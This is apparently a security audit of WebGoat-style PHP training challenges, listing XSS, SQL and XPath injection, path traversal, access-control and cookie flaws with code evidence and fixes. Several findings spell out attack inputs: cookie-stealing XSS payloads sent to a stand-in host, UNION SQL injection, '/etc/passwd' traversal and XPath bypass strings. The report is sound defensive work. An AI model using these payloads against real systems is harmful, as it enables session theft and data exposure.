
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected Cross-Site Scripting via unsanitized POST parameters
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            if (isset($_POST['user'])) {
                $userId = $this->getUserId($_POST['user']);
                $resource = $_POST['resource'];
                $userRole = \jf::$RBAC->Users->AllRoles($userId);
                $userRoleTitle = $userRole[0]['Title'];

                $string = "<h4>User $_POST[user] [".
                    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: Both `$_POST['user']` and `$_POST['resource']` are concatenated directly into the HTML string that is later appended to `$this->htmlContent` (line 87) and rendered to the browser, with no HTML/attribute encoding (`htmlspecialchars`) or validation. An attacker can submit `user` (or `resource`) as `<script>…</script>` or an event-handler payload (e.g. `" onfocus=... autofocus>`) and have arbitrary JavaScript execute in the victim's WebGoat session. Because the payload travels in a POST body, exploitation is easy with an auto-submitting form hosted on any external page (no CSRF token / referer check is performed before the reflection). Successful execution allows stealing the session cookie / performing authenticated actions as the logged-in user. The fix is to validate the parameters against the known user/resource whitelist and to escape all output with `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')`.

### [MEDIUM] Broken Access Control: elevated `account_manager` permission granted to the standard `user` role
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-269 (Improper Privilege Management)
- **Evidence**:
```php
        \jf::$RBAC->Permissions->Assign($roleId4, $permId5);
        \jf::$RBAC->Permissions->Assign($roleId2, $permId5);
```
- **Explanation**: `$roleId2` is the low-privileged `user` role (assigned to the "Shivam" account) and `$permId5` is the `account_manager` permission that is meant to be held only by the `admin` role (`$roleId4`, the "Mark" account). The second `Assign()` call gives every plain user the account-manager permission, so any authenticated low-privilege user passes the `\jf::Check('account_manager', $userId)` test at line 76 and obtains a privilege the matrix was supposed to reserve for administrators — a textbook privilege-escalation / access-control-matrix misconfiguration. The role-to-permission mapping must contain only the intended entries (removing line 139) and access decisions must be enforced server-side rather than only displayed.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Broken Access Control — Missing Authorization Check on User Deletion

- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete itself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` handler never enforces that only privileged (e.g. `admin`) users may delete accounts. The `$loggedInUserRole == "employee"` branch only flips a lesson-completion flag and then falls through unconditionally to `$this->deleteUser($_POST['user'])`. The only server-side check is that a user cannot delete *themselves*; any authenticated low-privileged user (an `employee` or `manager`) can tamper with the POST request and send `action=Delete` with an arbitrary `user=<id>` value to permanently delete other users from the `lesson_BusinessLayerAccessControl_users` table. The role is fetched server-side via `getRole()` but is never used to gate the operation, so the access control at the business layer is effectively absent. This is a classic missing-authorization (broken access control) flaw: an attacker who logs in with any valid account can perform destructive, out-of-scope actions intended only for administrators, resulting in unauthorized data destruction. A proper role check (e.g. reject unless `$loggedInUserRole === "admin"`) must guard the `deleteUser()` call.

## challenges/single/FailOpenAuthentication/index.php

### [CRITICAL] Authentication Bypass via Fail-Open Exception Handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:72`
- **CWE**: CWE-287
- **Evidence**:
```php
            if (!isset($_POST['username'])) {
                $this->addErrorMessage("Invalid username or password");
            } else {

                $this->saveSessionData(self::SESSION_NAME, $_POST['username']);

                try {
                    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                        // Login successful using valid credentials
                        // Do nothing
                    } else {
                        // Login not successful. Delete the session, show the message
                        $this->deleteSessionData(self::SESSION_NAME);
                        $this->addErrorMessage("Invalid username or password");
                    }
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
            }
```
- **Explanation**: The code only validates the presence of `username`. If the attacker submits the form without the `password` parameter, the expression `$_POST['password']` on line 79 raises an undefined-index error, which (with the framework's error handler / `\Throwable`-to-`\Exception` conversion) jumps into the `catch` block. The `catch` block never calls `deleteSessionData()`, so the session value written on line 76 survives, and line 99 then renders the authenticated "Welcome" state — the user is logged in without knowing the password. Any attacker can trigger this by sending `POST submit=<anything>&username=anything` with no `password` field (or by sending `username`/`password` as arrays, which also raises an error), obtaining full authentication bypass. The session is also established *before* credential verification, which is the classic fail-open pattern.

### [HIGH] Reflected Cross-Site Scripting via Unescaped Username
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
        $this->saveSessionData(self::SESSION_NAME, $_POST['username']);
...
    private function showWelcomeMessage($username)
    {
        $this->removeHTMLForm();
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
        <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
    }
```
- **Explanation**: The raw `$_POST['username']` value is stored in the session and later interpolated directly into the HTML response with no output encoding (`htmlspecialchars`/` htmlentities` is never applied) and no context validation. A payload such as `username=<script>document.location='http://evil.tld/?c='+document.cookie</script>` (or `<img src=x onerror=...>`) is executed in the victim's browser. Because the payload can be embedded in a URL-independent POST form (or delivered via a crafted page that auto-submits the form / via a link hitting the fail-open path above), this allows session/cookie theft, CSRF-token stealing and full account takeover actions performed in the victim's context.

### [MEDIUM] Hardcoded Credentials in Source
- **File**: `challenges/single/FailOpenAuthentication/index.php:31`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Valid account credentials are compiled into the source as class constants. Anyone with read access to the repository, the deployed artifact, or a stack trace / reflected source dump (this file also reads and outputs a local HTML file, increasing information-disclosure surface) learns a working username/password pair and can log in directly, bypassing the intended flow. Credentials must be loaded from a secret store or environment configuration and stored as a salted hash.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Broken Access Control – Unauthenticated access to privileged "configuration page"
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-862
- **Evidence**:
```
        if (preg_match("#/conf$#", $_REQUEST['__r'])) {
            $this->setCompleted(true);
            $this->showConfig();
        }
```
- **Explanation**: The "configuration page" — code that explicitly announces an administrative function ("You can reset the admin password", line 84) — is gated only by a value supplied by the client. `$_REQUEST['__r']` is taken verbatim from the query string, POST body **or** cookie (`$_REQUEST` merges them, and with `variables_order` including `GPCS` even from environment), and there is no session check, no role/privilege check, and no server-side state verifying that the caller is authorized to view or use the admin configuration screen. Any unauthenticated visitor can therefore reach the privileged screen simply by appending `?__r=/conf` (or by setting a `__r` cookie), and by additionally flipping the `completed` flag to `true`. This is the textbook "forced browsing" weakness: access control is based on an obscure, guessable URL/parameter rather than on authentication and authorization. Because the decision is driven purely by request data, an attacker can also automate the bypass (scanning for the hidden `/conf` endpoint) and, in a real application, chain it to the password-reset action that the page exposes, resulting in full administrative account takeover. The fix is to enforce session-based authentication/authorization on the server side before rendering the config page, instead of trusting a client-supplied path/parameter.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via `username` parameter
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
                $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
                $this->htmlContent .= $message;
```
- **Explanation**: The raw `$_POST['username']` value is interpolated directly into the HTML response with no escaping (`htmlspecialchars`/` htmlentities`). Reaching this branch requires `$_POST['username'] == "admin"`, which the attacker can satisfy trivially by posting `username=admin&color=green` themselves (the lesson even tells the user to brute-force this), so no victim interaction is needed to reach the sink. Because the payload is echoed in the same request, an attacker can craft an auto-submitting form (or CSRF/redirect-based POST) that injects e.g. `<script>...</script>` or an event handler attribute. The script runs in the victim's WebGoat session origin, allowing session/cookie theft, forged authenticated requests, DOM defacement, or credential harvesting — all with the revealed password string displayed to make the payload look legitimate.

### [LOW] Hardcoded Credential in Source Code
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The user password for the `admin` account is embedded as a plaintext constant in the source. Anyone with access to the repository, a source-disclosure misconfiguration, a backup/VCS file leak, or a decompiled/deployed artifact learns a valid account credential without needing to attack the running application. Secrets must be sourced from configuration/environment with per-deployment rotation rather than committed to code.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie issued without the HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie (named/used as a session identifier) is explicitly created with the seventh `httponly` parameter set to `false`, so the flag is omitted from the `Set-Cookie` header. Any JavaScript executing in the page origin (`document.cookie`, an injected XSS payload, or a malicious third‑party script) can read this cookie and exfiltrate it to an attacker-controlled server, enabling full session hijacking. The same call at line 76 re-issues the cookie, but the default `start()` path (line 60) always emits the non-HttpOnly variant, which is the state every user gets before interacting with the form.

### [LOW] Session cookie missing Secure and SameSite attributes
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
// ...
setcookie("unique2u", "SESSION-123456678", null, null, null, null, true);
```
- **Explanation**: Both `setcookie()` calls pass `null` for path, `null` for domain, `null` for the `secure` flag and (in this PHP signature version) no `samesite` option. Without `secure`, the cookie is transmitted over plain HTTP, so a network attacker performing an MITM/downgrade (or a page loaded over `http://`) can capture it in cleartext; without `SameSite=Lax/Strict` the cookie is sent on cross-site requests, making it usable for cross-site request forgery / session riding. Additionally, the "session" value is the hard-coded constant `SESSION-123456678`, identical for every user and reader of the source, so possession of the name/value grants access regardless of who set it (CWE-798/CWE-330 style predictable session token).

## challenges/single/HiddenFields/index.php

### [HIGH] Client-Controlled Price Used in Server-Side Purchase Calculation (Parameter Tampering)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision) — also CWE-472 (Assumption of Input Not Being Tampered With)
- **Evidence**:
```
        if (isset($_POST['submit'])) {

            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
        }
```
- **Explanation**: The unit price is never looked up from server-side product data; it is read straight from the HTTP request body (`$_POST['price']`, normally submitted as a form hidden field). An attacker using any proxy/intercept tool (Burp, curl, dev tools) simply edits the `price` parameter — e.g. `price=0.01&quantity=1000` — and the server accepts the tampered value, charges the "credit card" the attacker-supplied amount, and computes the total from untrusted input. Because there is no server-side validation against the authoritative catalog price, the attacker controls what they are billed (any price, including a negative value, which would result in a credit/refund being applied). The impact is arbitrary price manipulation of a purchase/checkout flow (financial loss), and it is trivially exploitable by anyone who can reach the endpoint.

### [HIGH] Authorization/Completion Decision Based on Attacker-Supplied Input
- **File**: `challenges/single/HiddenFields/index.php:68`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
```
- **Explanation**: The `setCompleted()` state change (an application-level security/trust decision) is gated only on a value the client supplies in the request body. An attacker does not need to intercept or modify anything legitimately priced — they can POST `price=1&quantity=1` directly (no browser or form needed) and the server will unconditionally mark the action as completed. Any sensitive state transition keyed on request parameters instead of validated server-side data can be forced by any unauthenticated/low-privileged user who can reach the handler. The fix is to derive the price from server-side product data (keyed by an item identifier) and never let the request influence the decision.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting via unsanitized `username` parameter
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            $userName = urldecode($_POST['username']);

            if (strpos($userName, "\n") !== false) {   // If the submission is correct
                $this->setCompleted(true);
                $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
            }
            $this->htmlContent .= " $userName";
```
- **Explanation**: Raw POST data is decoded and concatenated directly into `$this->htmlContent`, which is later rendered as HTML by the lesson template. No `htmlspecialchars()`/output encoding and no allow‑listing is applied. An attacker (or a victim via a crafted form/auto-submitted POST) can supply e.g. `username=<script>document.location='https://evil/'+document.cookie</script>` or `<img src=x onerror=...>`; the payload is reflected and executed in the victim's browser in the WebGoat session origin, leading to session cookie theft, CSRF-style state changes, and defacement/phishing. The explicit `urldecode()` on line 67 makes this worse: already-URL-encoded payloads are decoded a second time, so defenders that filter a single-encoded `%3Cscript%3E` still let `<script>` through after decoding.

### [MEDIUM] Double decoding of user input (CWE-188) defeats sanitization/filtering
- **File**: `challenges/single/LogSpoofing/index.php:67`
- **CWE**: CWE-188
- **Evidence**:
```php
            $userName = urldecode($_POST['username']);
```
- **Explanation**: PHP already URL-decodes the request body, so calling `urldecode()` again on the result performs a second decoding pass. Any filter/WAF or application check written against the original `$_POST['username']` value sees a different string than what is later used (line 69–73). An attacker can encode a payload once (`%250d%250a%253Cscript%253E`) so that it only materializes after the second decode, bypassing validation of the raw parameter and reaching the reflected HTML output as an active script/newline payload. Normalizing input once at the trust boundary (and encoding on output) is required to make the checks on lines 69–73 meaningful.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via unsanitized `$_POST['station']` parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
    private function getWeatherInfo($id = null)
    {

        if ($id == null) {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME);
        } else {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
        }
    }
```
- **Explanation**: `getWeatherInfo()` is called with the raw, unvalidated `$_POST['station']` value (line 106: `$queryResults = $this->getWeatherInfo($_POST['station']);`). Because the `station` column is numeric, no quoting is required, so an attacker can terminate the literal and append arbitrary SQL: e.g. `station=1 OR 1=1`, `station=1 UNION SELECT user,password,1,1,2 FROM users`, or, with stacked queries / MySQL multi-statement support, `1; DROP TABLE ...`. The result of `jf::SQL()` is returned to the caller, so UNION-based data exfiltration is directly visible, and the row count also drives the `setCompleted(true)` lesson state. Impact: full read of the database schema/data, potential data modification/destruction, and — depending on DB account privileges and `INT OUTFILE`/`LOAD_FILE` permissions — file read/write or remote code execution on the database host. Fix: use a bound parameter (`WHERE station = ?`) or cast to integer with `(int)$_POST['station']`.

### [HIGH] Reflected Cross-Site Scripting through `$_POST['station']` echoed into HTML
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
            // Show that query that is being executed
            $this->htmlContent .= "<div class='alert alert-warning'>
                SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw POST parameter `station` is concatenated straight into the HTML response with no `htmlspecialchars()`/`htmlentities()` encoding. An attacker can craft a link/form that posts `station=<img src=x onerror=alert(document.cookie)>` (or any arbitrary `<script>` payload) to this endpoint; the victim's browser executes it in the application origin. This allows session cookie theft (if not `HttpOnly`), CSRF-style state-changing requests against the app, and full DOM/page defacement. Because the parameter is also injected into the SQL statement, the same field is usable for both XSS and SQLi. Fix: encode with `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')` before output.

### [MEDIUM] Unencoded database values rendered into HTML response
- **File**: `challenges/single/NumericSQLInjection/index.php:111`
- **CWE**: CWE-79
- **Evidence**:
```php
                $this->htmlContent .= "
                <tr>
                    <td>$result[station]</td>
                    <td>$result[name]</td>
                    <td>$result[state]</td>
                    <td>$result[min_temp]</td>
                    <td>$result[max_temp]</td>
                </tr>";
```
- **Explanation**: Query results are interpolated into HTML table cells without output encoding. Combined with the SQL injection above, an attacker can inject markup into the returned rows via a `UNION SELECT '<script>…</script>',…` payload (the string columns `name`/`state` are echoed verbatim), achieving stored/persistent XSS that executes for every user who views the page. The same unencoded pattern also appears in the option list at line 69 (`<option value='$stationInfo[station]'>$stationInfo[name]</option>`), where an injected `'` would additionally break out of the attribute context. Fix: HTML-encode all values on output.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal / Arbitrary File Read via unsanitized `file` POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86`
- **CWE**: CWE-22
- **Evidence**:
```
            $fileName = $_POST['file'];
            $filePath = $allowedDir.$fileName;

            if (file_exists($filePath)) {
                // Add pre tags so that file is displayed in actual format
                $this->htmlContent .= "$fileName<pre>";
                $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly onto the intended base directory (`__DIR__."/files/"`) without any canonicalisation or traversal filtering (`../`, URL-encoded `%2e%2e%2f`, absolute paths, NUL bytes, PHP stream wrappers such as `php://filter/convert.base64-encode/resource=...`). An attacker (or the user simply tampering with the POST body, as the lesson hints) submits e.g. `file=../../../etc/passwd` or `file=../../../webgoat/src/main/resources/webgoat.properties`, and `file_get_contents()` returns the contents of any file readable by the web-server user. This leaks source code, configuration, and on many hosts credentials/keys/`/etc/shadow`-adjacent data, and combined with `php://` wrappers can disclose source or achieve further impact. The lesson also treats a `/` in the name as "success", confirming traversal is the intended reachable attack, i.e. the control is genuinely bypassable in production-like usage.

### [MEDIUM] Reflected/Stored XSS: unescaped user input and file contents echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
                $this->htmlContent .= "$fileName<pre>";
                $this->htmlContent .= file_get_contents($filePath);
                $this->htmlContent .= "</pre>";
```
- **Explanation**: `$fileName` (raw `$_POST['file']`) is written into the HTML response with no `htmlspecialchars()`/encoding, and the contents of the requested file are injected verbatim as well. Because the path is not restricted (see the traversal issue), an attacker can point the parameter at any attacker-influenced file (e.g. a log file, an uploaded file, or via a `php://` wrapper) whose bytes contain `<script>…</script>`, and the payload executes in the victim's browser context. Even with only the direct parameter, a crafted POST body (delivered via an auto-submitting form on an attacker page, CSRF-style) reflects arbitrary markup/JS into the lesson page, enabling session/cookie theft, session-riding and state-changing requests as the logged-in user.

## challenges/single/SessionFixation/index.php

### [MEDIUM] Stored/Reflected XSS via unescaped email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: `$emailContent` originates from `$_POST['content']` (line 79), which is stored in the session and later rendered directly into the HTML response with no output encoding or sanitization. An attacker can supply a payload such as `<img src=x onerror=alert(document.cookie)>?SID=` in the `content` field. The `strpos` check on line 76 only requires that `"?SID="` be present anywhere in the string, so arbitrary HTML/JS before it is preserved. When the victim views Stage 2, the payload executes in their browser, enabling session cookie theft, credential phishing, or actions performed in the victim's authenticated context.

### [MEDIUM] Reflected XSS / Host header injection via `$_SERVER[HTTP_HOST]` and `$_SERVER[REQUEST_URI]`
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
private function replaceURLInContent()
{
    $anchor = "<a href='?'";
    $anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";

    $this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
}
```
- **Explanation**: `$_SERVER[HTTP_HOST]` and `$_SERVER[REQUEST_URI]` are attacker-controllable (Host header / request URI) and are interpolated directly into an HTML `href` attribute without any encoding or validation. A crafted `Host` header or a URI containing a single quote (e.g. `x' onmouseover='alert(1)`) breaks out of the attribute and injects arbitrary HTML/JavaScript into the page rendered by `showStage1()`. This yields reflected XSS and can also be abused for Host-header poisoning / cache-poisoning depending on infrastructure.

## challenges/single/WeakAuthenticationCookie/index.php

### [CRITICAL] Authentication bypass via predictable/forgeable session token
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91`
- **CWE**: CWE-330
- **Evidence**:
```php
        // If cookie already exists, verify it
        if (isset($_COOKIE[self::AUTH_COOKIE])) {

            if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME1);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME2);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
```
```php
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: The server's sole proof of identity is the `AuthCookie` value, which is produced by a trivially reversible "encoding" (increment each byte by 1, then reverse the string) over `username + "12345"` with a hard-coded salt. There is no server-side session, no MAC/signature, no randomness and no expiry. An unauthenticated attacker can therefore compute the valid token for any user (`encode("alice12345") == "65432ubphfx"` …) offline and simply send `AuthCookie=<computed value>` to obtain an authenticated session as any of the three principals (`webgoat`, `owasp`, `alice`). Because the cookie is deterministic, a token captured once (over HTTP, from a shared machine, or via XSS/`HttpOnly`-less cookie theft) is replayable forever, and the "logout" action cannot revoke it.

### [MEDIUM] Hard-coded credentials and hard-coded token salt in source
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:31`
- **CWE**: CWE-798
- **Evidence**:
```php
    const AUTH_COOKIE = "AuthCookie";
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
- **Explanation**: Usernames, passwords and the "secret" that protects the authentication token are all embedded in the source code (`$this->encode(self::USERNAME1.self::SALT)`). Anyone who obtains the code (source leak, repository exposure, decompilation, backup file disclosure) can mint valid sessions for every account without ever logging in. The salt is also a 5-byte, fully predictable, non-secret value, so it provides no protection for the token derivation and cannot be rotated without a code change.

### [MEDIUM] Authentication cookie never expires server-side; logout is client-side only
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:84`
- **CWE**: CWE-613
- **Evidence**:
```php
        if (isset($_POST['logout'])) {
            setcookie(self::AUTH_COOKIE, "", time() - 3600);
            unset($_COOKIE[self::AUTH_COOKIE]);
        }
```
- **Explanation**: Logout only instructs the browser to delete the cookie; nothing on the server invalidates the value. Since the token is a deterministic function of the username and hard-coded salt, the same `AuthCookie` value continues to be accepted at line 91 indefinitely after logout, on any machine, from any IP. A token harvested from a shared/kiosk workstation or logged proxy remains a permanent back door, and there is no session expiry or revocation mechanism at all.

### [LOW] Sensitive authentication cookie set without HttpOnly, Secure or SameSite flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```php
            if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
                setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
                $this->showWelcomeMessage($_POST['username']);
```
- **Explanation**: `setcookie()` is called with only the name and value, so the authentication credential is issued without `HttpOnly`, `Secure`, or `SameSite` attributes (and without an explicit path/domain). The cookie is therefore readable by any injected script (`document.cookie`) and transmittable over plain HTTP, and it is attached to cross-site requests — enabling session theft and CSRF-style use of the credential once an XSS or a network-position attacker is present.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query via unsanitized POST parameters
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-943 (Improper Neutralization of Special Elements in Data Query Logic) — XPath injection (cf. CWE-89)
- **Evidence**:
```php
        if (isset($_POST['submit'])) {

            $xml = simplexml_load_file($filePath);

            try {
                $employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The raw `$_POST['username']` and `$_POST['pass']` values are interpolated directly into the XPath expression string with no escaping, quoting, or validation, and the resulting expression is evaluated by `SimpleXML::xpath()`. An attacker can break out of the single-quoted literal and change the query semantics. For example, submitting `username = a' or '1'='1` and `pass = a' or '1'='1` yields the expression:

```
/employees/employee[loginID='a' or '1'='1' and passwd='a' or '1'='1']
```

which matches every employee node, so the credential check is completely bypassed (authentication bypass). Because the matched nodes are then rendered into the response (lines 81–88), the attacker enumerates and discloses the full employee dataset (`loginID`, `accountno`, `salary`) — an information-disclosure/PII and financial-data leak. XPath also supports boolean and positional predicates, so an attacker can perform blind, character-by-character extraction of any node value (including the `passwd` values) using expressions such as `a' or substring(/employees/employee[1]/passwd,1,1)='x' or loginID='`, and can use functions like `count()` to confirm guesses. Depending on the payload, deeply nested/recursive XPath evaluation can also be abused for denial of service. The fix is to never build query strings from user input: fetch candidate nodes with a static path and compare `loginID`/`passwd` with a constant-time string comparison (ideally a hashed password), or bind values so that quotes cannot alter the expression grammar.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (unescaped `$_POST['pin']` echoed into HTML response)
- **File**: `challenges/single/XSS1/index.php:68`
- **CWE**: CWE-79
- **Evidence**:
```php
        if (isset($_POST['submit'])) {

            $pin = $_POST['pin'];

            if (!is_numeric($pin) || (strlen($pin) != 3)) {
                $message = "Sorry, the pin '$pin' is Invalid";
                $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
            } else {
```
- **Explanation**: The raw request parameter `$_POST['pin']` is concatenated into `$message` and then interpolated directly into the generated HTML document (`$this->htmlContent`) with no context-appropriate output encoding — no `htmlspecialchars()`, no templating auto-escape, no CSP enforcement in the lesson output. Because the value is emitted inside an HTML element body and wrapped in single quotes (`'$pin'`), any markup characters that reach this sink terminate the surrounding markup and are parsed by the browser, allowing an attacker to inject arbitrary `<script>`/event-handler HTML that executes in the victim's origin (this is exactly the flow the lesson is built to demonstrate — the hints on lines 56-60 ask for cookie and form-field theft, i.e. `document.cookie` exfiltration of the `JSESSIONID` session token and scraping of the credit-card field rendered by `content.html`). Exploitation: the attacker hosts a page containing an auto-submitted form (or fetch of the POST endpoint) targeting the lesson URL; when an authenticated user visits it, the injected script runs with the victim's session cookie and the lesson DOM, enabling session hijacking, state-changing actions and credential/card-number theft. The only control in front of the sink is the `is_numeric($pin) && strlen($pin) == 3` test, which is a validation-on-input "deny" style check applied to a value that is later used as HTML — such input validation is not a substitute for output encoding and any weakening/removal of that filter (or a change of sink context) immediately yields a live XSS, so the sink itself is the defect: the user-controlled value must be escaped with `htmlspecialchars($pin, ENT_QUOTES, 'UTF-8')` before being placed in the response.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) in guestbook messages
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
        $allMessages = $this->getMessages();
        if ($allMessages) {     //If there are some messages
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
        }
```
- **Explanation**: User input taken from `$_POST['message']` (line 65) is persisted verbatim into the `lesson_XSS2_messages` table via `addMessage()` (line 111, the parameter is bound for SQL, but no output encoding is applied). When the lesson page is rendered, the stored value is concatenated directly into the HTML response inside `<li>...</li>` with no `htmlspecialchars()`/`strip_tags()` encoding and no output escaping context. An attacker submits a message such as `<script>new Image().src='//evil.tld/?c='+document.cookie</script>` or `<img src=x onerror=...>`; the payload is stored and then executed in the browser of every user (and, in WebGoat deployments, of instructors/admins viewing the lesson) who loads the page. Because the payload is persistent, it fires repeatedly against all victims, enabling session/cookie theft, credential harvesting via injected forms, CSRF-style state-changing requests using the victim's session, page defacement, and keylogging. This is the classic persistent XSS flaw the lesson is meant to demonstrate, and it is exploitable without authentication beyond reaching the lesson endpoint.

## challenges/single/XSS3/index.php

### [HIGH] Reflected Cross-Site Scripting via unsanitized `$_POST['message']`
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
```
- **Explanation**: The raw value of the `message` request parameter is handed directly to the lesson's message renderer without any encoding, filtering or context-appropriate escaping at this layer. `addMessage()` appends to the lesson HTML body (the same buffer that is later concatenated with `file_get_contents(__DIR__."/content.html")` and emitted to the browser), so any markup in the parameter is interpreted as HTML. An attacker crafts a form/auto-submitting page (or simply a link with a POST body) containing e.g. `<message><img src=x onerror=/*code*/></message>`; when a logged-in WebGoat user submits it, the payload executes in the victim's origin. That allows session/cookie theft, CSRF-style state changes against the app (e.g. completing other lessons, changing account data), and full DOM manipulation/phishing in a trusted context. Because this challenge page additionally renders attacker-influenced content through DOM sinks, the injected script also has full access to the page's DOM and JS API. The fix is to HTML-encode the value on output (`htmlspecialchars($msg, ENT_QUOTES, 'UTF-8')`) or otherwise sanitize it before it is added to the HTML buffer.
